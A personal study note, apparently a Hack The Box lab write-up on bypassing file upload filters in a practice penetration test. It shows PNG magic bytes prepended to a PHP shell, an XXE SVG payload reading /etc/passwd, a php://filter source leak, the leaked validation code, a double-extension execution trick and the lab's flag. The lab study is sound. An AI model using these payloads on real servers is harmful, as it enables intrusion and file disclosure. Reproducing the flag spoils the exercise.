---
"Type:": HTB_Section
tags:
  - assessment
  - htb
  - fileuploads
  - section
  - web
Links:
  - "[[File upload attacks with File Inclusion vulnerability]]"
  - "[[Other file upload attacks]]"
  - "[[Introduction to file uploads]]"
  - "[[Bypassing File Upload Blacklist Filters]]"
  - "[[Bypassing File Upload Client Side Validation]]"
  - "[[Bypassing file upload Whitelist filters]]"
---
___

> [!Scenario] Scenario
> You are contracted to perform a penetration test for a company's e-commerce web application. The web application is in its early stages, so you will only be testing any file upload forms you can find.

Let's try to then read the source code and find why it is vulnerable to these attacks:
```
154.57.164.65:42660
```

Lets try to add the binary MIME magic bytes of a PNG file to our malicious php file:
```bash
printf '\x89\x50\x4E\x47\x0D\x0A\x1A\x0A' > header.bin
```
```bash
cat header.bin script.php > output.php
```
With this we managed to bypass the content MIME restrictions.
Now lets try to fuzz for dangerous file extensions, although we still haven't figured out if the file gets uploaded and stored in the back-end server somewhere we are still figuring that out.
Seems like `phar` file ext works. The challenge now is finding out how to actually execute this code somehow.
Finding where in the back-end is it being stored.
No luck yet, seems like SVG images are allowed let's try to leverage this to get a file disclosure.
We successfully found a file disclosure by leveraging SVG files:
```
Content-Disposition: form-data; name="uploadFile"; filename="virus2.svg"
Content-Type: image/svg

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg>&xxe;</svg>
```
```
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
(...)
```
For large files we need to use a base64 wrapper to read the contents:
```
php://filter/convert.base64-encode/resource=/var/www/html/contact/upload.php
```
Excellent found the source code:
```php
<?php
require_once('./common-functions.php');

// uploaded files directory
$target_dir = "./user_feedback_submissions/";

// rename before storing
$fileName = date('ymd') . '_' . basename($_FILES["uploadFile"]["name"]);
$target_file = $target_dir . $fileName;

// get content headers
$contentType = $_FILES['uploadFile']['type'];
$MIMEtype = mime_content_type($_FILES['uploadFile']['tmp_name']);

// blacklist test
if (preg_match('/.+\.ph(p|ps|tml)/', $fileName)) {
    echo "Extension not allowed";
    die();
}

// whitelist test
if (!preg_match('/^.+\.[a-z]{2,3}g$/', $fileName)) {
    echo "Only images are allowed";
    die();
}

// type test
foreach (array($contentType, $MIMEtype) as $type) {
    if (!preg_match('/image\/[a-z]{2,3}g/', $type)) {
        echo "Only images are allowed";
        die();
    }
}

// size test
if ($_FILES["uploadFile"]["size"] > 500000) {
    echo "File too large";
    die();
}

if (move_uploaded_file($_FILES["uploadFile"]["tmp_name"], $target_file)) {
    displayHTMLImage($target_file);
} else {
    echo "File failed to upload";
}
```
File we are looking for should be in
`contact/user_feedback_submissions/261010_filename`
Now lets bruteforce the code execution.
Got file execution with `user_feedback_submissions/261010_shell..phar.png`
Flaaaaaag:
`HTB{m4573r1ng_upl04d_3xpl0174710n}`